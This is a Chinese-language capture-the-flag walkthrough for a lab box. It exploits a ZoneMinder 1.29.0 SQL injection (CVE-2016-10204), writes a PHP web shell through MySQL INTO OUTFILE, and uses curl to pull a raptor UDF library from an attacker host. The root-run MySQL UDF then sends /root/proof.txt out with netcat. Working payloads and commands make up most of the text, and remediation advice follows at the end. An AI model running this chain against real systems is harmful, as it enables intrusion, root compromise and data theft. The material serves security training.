# Camera Database — Writeup

## 目标与环境

目标是从靶机初始状态出发，发现监控管理应用中的 SQL 注入，将它转化为 Web 命令执行，再利用 MySQL 的 UDF（User-Defined Function，用户定义函数）取得容器内最高权限，最后读取 Root Flag。

本题只有一个最终 Flag。取得 `www-data` 是中间立足点，不是独立的 Flag 阶段。

先设置目标和攻击端地址，后续命令中的两个变量分别代表靶机和攻击机的可达地址：

```bash
$ TARGET='<TARGET_IP>'
$ ATTACKER='<ATTACKER_IP>'
```

## 1. 识别对外服务

先扫描完整 TCP 端口范围。不要只依赖 Nmap 根据常见端口号推断出的服务名称，尤其要留意非标准 HTTP 端口。

```bash
$ nmap -Pn -p- -sC -sV -oN pebbles.nmap "$TARGET"
```

当前靶机对外提供的服务如下：

| 端口 | 服务 | 初始观察 |
|---|---|---|
| 21/tcp | vsftpd | FTP 服务，匿名登录不可用 |
| 22/tcp | OpenSSH | SSH 服务，当前没有可直接使用的凭据 |
| 80/tcp | Apache / PHP | Pebbles 登录页面 |
| 3305/tcp | Apache / PHP | Ubuntu Apache 默认页面 |
| 8080/tcp | Apache | 根路径反向代理到 Tomcat 页面 |

MySQL 的 3306 端口、Tomcat AJP 的 8009 端口以及 Tomcat 实际监听的 18080 端口都只绑定在靶机容器内部，不应从攻击端直接访问。

浏览三个 HTTP 入口，确认它们不是同一个站点的简单副本：

```bash
$ curl -i "http://$TARGET/"
$ curl -i "http://$TARGET:3305/"
$ curl -i "http://$TARGET:8080/"
```

80 端口展示 Pebbles 登录页面；3305 端口展示 Apache 默认页面；8080 端口的根路径显示 Tomcat 页面。它们都没有直接链接到真正存在漏洞的 ZoneMinder 管理界面。

## 2. 发现 ZoneMinder

3305 端口的默认页面没有提供明显的业务入口，因此需要检查站点目录，而不是把默认页面当作目标应用本身。

```bash
$ dirb "http://$TARGET:3305/" /usr/share/dirb/wordlists/common.txt

==> DIRECTORY: http://<TARGET_IP>:3305/zm/
```

访问发现的目录：

```bash
$ curl -sS "http://$TARGET:3305/zm/index.php" | grep -i -m 1 'ZoneMinder'
```

页面显示 ZoneMinder Console，版本为 **1.29.0**。当前重建镜像中的 ZoneMinder 是从 Ubuntu 16.04 历史软件包安装的真实上游程序，并非仿制页面或模拟接口。

当前 Apache 配置还使同一 `/zm/` 别名可从 80、3305 和 8080 访问；8080 的根路径仍由真实 Tomcat 提供。不同公开 Writeup 对原机各监听端口上的 `/zm/` 可见性记录并不完全一致，因此应以当前靶机实际响应为准。

## 3. 理解请求如何进入存在漏洞的查询

ZoneMinder 的入口是 `/zm/index.php`。它根据请求参数 `request` 选择对应的 AJAX 处理文件。提交日志查询时，请求中的：

- `view=request`
- `request=log`
- `task=query`

会将处理流程送入 `web/ajax/log.php` 的日志查询分支。

这里需要区分“请求被路由到哪个 PHP 文件”和“哪个参数最终进入 SQL”。`task=query` 选择日志查询逻辑；真正的问题是查询分支如何构造 SQL。

ZoneMinder 1.29.0 上游代码从 POST 请求读取 `limit`：

```php
$limit = isset($_POST['limit'])?$_POST['limit']:100;
```

随后将其直接拼接到 SQL：

```php
$sql .= " order by ".$sortField." ".$sortOrder." limit ".$limit;
```

这里的 `limit` 本应是一个整数，用于限制返回的日志记录数量。正常实现应先验证并转换为整数，或通过安全的查询构造方式处理；当前代码却把用户提交的字符串直接放进 SQL 语句。数据库收到的已经不是一个受约束的数值，而是 SQL 语句的一部分。

这使攻击者能够结束原来的查询语句，并追加另一条 SQL 语句。该问题对应 ZoneMinder 1.29.0 的 CVE-2016-10204，Exploit-DB 编号为 41239。

### 用时间差验证堆叠查询

先通过日志查询接口发送一个包含 `SLEEP(5)` 的输入：

```bash
$ curl -sS -o /dev/null -w 'elapsed=%{time_total}s\\n' \
  --data-urlencode 'view=request' \
  --data-urlencode 'request=log' \
  --data-urlencode 'task=query' \
  --data-urlencode 'limit=100;(SELECT * FROM (SELECT(SLEEP(5)))probe)#' \
  "http://$TARGET:3305/zm/index.php"
```

观察请求耗时是否比普通查询多出约 5 秒。若数据库执行了注入的表达式，响应时间就会受到 `SLEEP(5)` 的影响。这里验证的是数据库是否执行了追加的 SQL，而不是根据页面是否显示错误来猜测漏洞。

这种注入属于 stacked queries：原查询后面可以追加新的 SQL 语句。后续利用正是依靠这一点执行数据库文件操作。

## 4. 通过 MySQL 文件写入取得 PHP 命令执行

SQL 注入本身运行在 ZoneMinder 的数据库连接中。当前镜像为 ZoneMinder 数据库账户授予了全局 DBA 权限，其中包括所需的文件操作权限。MySQL 启动时还使用了允许服务器端文件操作的配置。

MySQL 的 `SELECT ... INTO OUTFILE` 会让数据库服务器在**靶机文件系统**中创建文件。它不是把文件写到攻击端，也不是由 PHP 代码自行写文件。

当前靶机中，3305 端口的 Apache 文档根目录是 `/var/www/html`。因此可以将 PHP 文件写入这个目录，再通过 3305 端口访问它。80 端口使用另一个文档根目录 `/var/www/pebbles`，不能因为两个端口都由 Apache 提供服务，就假定它们会访问同一目录。

先定义一个用于提交 SQL 的函数。每次调用都会通过 ZoneMinder 原有的日志查询请求发送一条追加语句：

```bash
$ send_sql() {
    curl -sS -o /dev/null \
      --data-urlencode 'view=request' \
      --data-urlencode 'request=log' \
      --data-urlencode 'task=query' \
      --data-urlencode "limit=100;$1#" \
      "http://$TARGET:3305/zm/index.php"
}
```

生成一个不容易与已有文件冲突的文件名，并写入 PHP 命令入口：

```bash
$ SHELL_NAME="ttp-rce-$(date +%s).php"
$ PHP='<?php echo shell_exec(base64_decode($_GET[chr(99)])); ?>'
$ send_sql "SELECT '$PHP' INTO OUTFILE '/var/www/html/$SHELL_NAME'"
```

这里的 PHP 文件只负责读取 GET 参数 `c`，对其进行 Base64 解码，再把解码后的命令交给 `shell_exec()`。使用 Base64 是为了避免命令中的空格、引号和特殊字符破坏 URL 参数。

通过 3305 端口调用它：

```bash
$ CMD=$(printf '%s' 'id' | base64 -w0)
$ curl --get --data-urlencode "c=$CMD" "http://$TARGET:3305/$SHELL_NAME"
```

返回结果中的用户应为 `www-data`。这说明 SQL 注入已经通过数据库文件写入转化为 PHP 命令执行。

**文件所有者和 PHP 执行身份不是一回事。** 文件是 MySQL 创建的，因此它的所有者反映 MySQL 进程的操作系统身份；当 Apache 随后执行这个 PHP 文件时，命令则由 Apache 工作进程以 `www-data` 身份运行。不能因为文件由 root 所有，就认为 PHP 命令也自动以 root 执行。

## 5. 从 MySQL UDF 到容器 Root

现在已经有了 `www-data` 命令执行能力，但它无法直接读取权限为 root 的文件。下一步要理解 MySQL 的进程权限。

当前靶机有两个不同层次的身份：

1. **MySQL 数据库账户**：ZoneMinder 使用的 `zmuser`。它被授予全局 DBA 权限，因此注入语句可以执行所需的数据库管理和文件操作。
2. **MySQL 操作系统进程**：当前靶机故意以容器 UID 0 启动 `mysqld`。这才决定了 MySQL 在文件系统中创建文件、加载扩展和执行系统命令时所拥有的操作系统权限。

数据库账户拥有 DBA 权限，并不意味着该数据库账户就是 Linux root。真正造成权限提升的是：攻击者能够让一个以 root 身份运行的 MySQL 进程加载并调用执行系统命令的 UDF。

### 准备与传输 UDF

MySQL UDF（User-Defined Function）允许服务器加载共享库，并将库中的函数注册为 SQL 函数。经典的 `raptor_udf2` 实现提供了 `do_system` 函数，它通过 C 运行库的 `system()` 执行操作系统命令。

在攻击端取得 Exploit-DB 1518 的源码，并针对目标的 64 位 MySQL 5.7 环境编译共享库。编译环境需要相应的 MySQL 开发头文件：

```bash
$ searchsploit -m linux/local/1518.c
$ gcc -g -c 1518.c -o 1518.o
$ gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so 1518.o -lc
$ file raptor_udf2.so
```

检查生成文件是目标架构可加载的 64 位 ELF 共享库。UDF 不是普通脚本；它必须符合目标 MySQL 进程的架构和加载接口。

在攻击端共享库所在目录启动 HTTP 服务：

```bash
$ python3 -m http.server 8000 --bind 0.0.0.0
```

再通过已经取得的 PHP 命令入口，让靶机从攻击端下载文件：

```bash
$ DOWNLOAD="curl -fsS http://$ATTACKER:8000/raptor_udf2.so -o /tmp/raptor_udf2.so && chmod 0644 /tmp/raptor_udf2.so"
$ CMD=$(printf '%s' "$DOWNLOAD" | base64 -w0)
$ curl --get --data-urlencode "c=$CMD" "http://$TARGET:3305/$SHELL_NAME"
```

此时共享库位于靶机的 `/tmp/raptor_udf2.so`。注意，`LOAD_FILE()` 读取的是数据库服务器所在机器上的文件，所以必须先把共享库传输到靶机，不能把攻击端的本地路径直接交给 MySQL。

### 确认插件目录

MySQL 只能从允许的目录加载 UDF 共享库。先查询当前服务的真实插件目录，而不是假设所有发行版都使用相同路径：

```bash
$ PLUGIN_PROBE="ttp-plugin-dir-$(date +%s).txt"
$ send_sql "SELECT @@plugin_dir INTO OUTFILE '/var/www/html/$PLUGIN_PROBE'"
$ PLUGIN_DIR=$(curl -fsS "http://$TARGET:3305/$PLUGIN_PROBE" | tr -d '\\r\\n')
$ printf 'MySQL plugin_dir: %s\\n' "$PLUGIN_DIR"
```

`@@plugin_dir` 返回 MySQL 当前配置的插件目录。这里再次使用 `INTO OUTFILE`，只是为了把查询结果通过已有的 HTTP 文件访问路径取回攻击端。

### 将共享库写入插件目录并注册函数

接下来利用同一个 SQL 注入点完成四个数据库操作：

```bash
$ PLUGIN_PATH="${PLUGIN_DIR%/}/raptor_udf2.so"
$ send_sql "CREATE TABLE zm.ttp_udf_stage (payload LONGBLOB)"
$ send_sql "INSERT INTO zm.ttp_udf_stage VALUES (LOAD_FILE('/tmp/raptor_udf2.so'))"
$ send_sql "SELECT payload FROM zm.ttp_udf_stage INTO DUMPFILE '$PLUGIN_PATH'"
$ send_sql "CREATE FUNCTION do_system RETURNS INTEGER SONAME 'raptor_udf2.so'"
```

每一步承担不同作用：

- `CREATE TABLE` 创建一个临时的二进制数据暂存位置。
- `LOAD_FILE()` 让 MySQL 从靶机本地文件系统读取 UDF 共享库，并将字节存入表中。
- `INTO DUMPFILE` 将字段内容按原始二进制写入插件目录。它与面向文本导出的 `INTO OUTFILE` 不同，不会把共享库当成普通文本记录处理。
- `CREATE FUNCTION ... SONAME` 告诉 MySQL 加载指定共享库，并把其中的 `do_system` 注册为 SQL 函数。

这些语句仍然通过 ZoneMinder 的数据库连接执行，不需要另外登录 MySQL。注入点让攻击者能够使用应用已有的数据库连接权限执行它们。

### 以 MySQL 进程身份执行命令

在攻击端另开一个终端，等待靶机发送 Flag：

```bash
$ nc -lvnp 9001
```

通过 SQL 注入调用 UDF，让 MySQL 读取最终目标文件并把内容发送到攻击端：

```bash
$ send_sql "SELECT do_system('cat /root/proof.txt | nc -nv $ATTACKER 9001')"
```

监听终端会收到完整 Flag。这里执行 `cat` 的不是 `www-data`，而是调用 UDF 的 MySQL 服务进程。由于当前靶机的 `mysqld` 以容器 UID 0 运行，`do_system` 调用的系统命令也以容器 root 身份执行。

这条链的关键并不是 UDF 本身具有 root 权限，而是**MySQL 加载 UDF 时沿用了 MySQL 服务进程的操作系统权限**。如果 MySQL 以专用的低权限账户运行，同样的 UDF 也只会获得该低权限账户的权限。

## 漏洞根因与修复

这条攻击链由多个权限边界失效叠加而成：

1. ZoneMinder 将未经验证的 `limit` 字符串直接拼接进 SQL，形成堆叠查询 SQL 注入。
2. 数据库账户拥有全局 DBA 和文件操作权限，允许注入语句读写服务器文件并注册 UDF。
3. MySQL 的文件操作限制没有阻止攻击者把 PHP 写入 Apache 文档根目录，也没有阻止把共享库写入插件目录。
4. MySQL 进程以 root 运行，导致 UDF 中的系统命令直接继承容器 root 权限。

对应的修复措施是：

- 升级到已修复的 ZoneMinder 版本，并对 `limit` 进行严格整数验证；所有动态 SQL 标识符也应使用白名单。
- 为 ZoneMinder 创建最小权限数据库账户，移除全局 DBA、`FILE`、`CREATE FUNCTION` 和不必要的 `GRANT OPTION`。
- 使用 `secure_file_priv` 将数据库文件操作限制在专用目录，禁止数据库向 Web 文档根目录写入可执行文件。
- 让 MySQL 以专用、无特权的系统账户运行，禁止以 root 启动。
- 收紧 MySQL 插件目录权限，并审计 UDF 注册和共享库加载行为。

## 当前重建与原题的边界

- ZoneMinder 1.29.0 的应用代码来自真实上游软件包；漏洞不是通过模拟路由实现的。
- 原题 Pebbles 首页的私有源码没有公开。当前 80 端口登录页是根据公开观察结果制作的行为重建，不声称与原页面逐像素一致。
- 当前镜像在 8080 端口由 Apache 反向代理真实 Tomcat 9.0.30，同时保留 ZoneMinder 的访问路径；Tomcat 实际 HTTP 监听端口仅绑定在容器 loopback。
- 当前数据库使用 `zmuser` 作为应用连接账户，并为复现所需的链路授予全局 DBA 权限；不要把它与 Linux root 混为一谈。
- 当前 E2E 使用独立攻击容器构建的测试 UDF 验证共享库加载和 UID 0 执行。玩家解题时需要自行准备并传输兼容的 UDF 共享库；靶机镜像没有预置测试 UDF。

## 参考资料

- ZoneMinder 1.29.0 上游源码：[web/index.php](https://github.com/ZoneMinder/zoneminder/blob/v1.29.0/web/index.php)、[web/ajax/log.php](https://github.com/ZoneMinder/zoneminder/blob/v1.29.0/web/ajax/log.php)。
- Ubuntu Security Notice：[CVE-2016-10204](https://ubuntu.com/security/CVE-2016-10204)。
- Exploit-DB：[ZoneMinder 1.29/1.30 SQL Injection — 41239](https://www.exploit-db.com/exploits/41239)。
- Exploit-DB：[MySQL UDF — 1518](https://www.exploit-db.com/exploits/1518)。
- Juan Nemiña：[Pebbles — Proving Grounds](https://www.juannemina.com/writeups/pebbles-proving-grounds/)。
- The Open Door：[Pebbles — Proving Grounds Linux writeup](https://theopendoor.jaimecarmena.es/en/pebbles.html)。
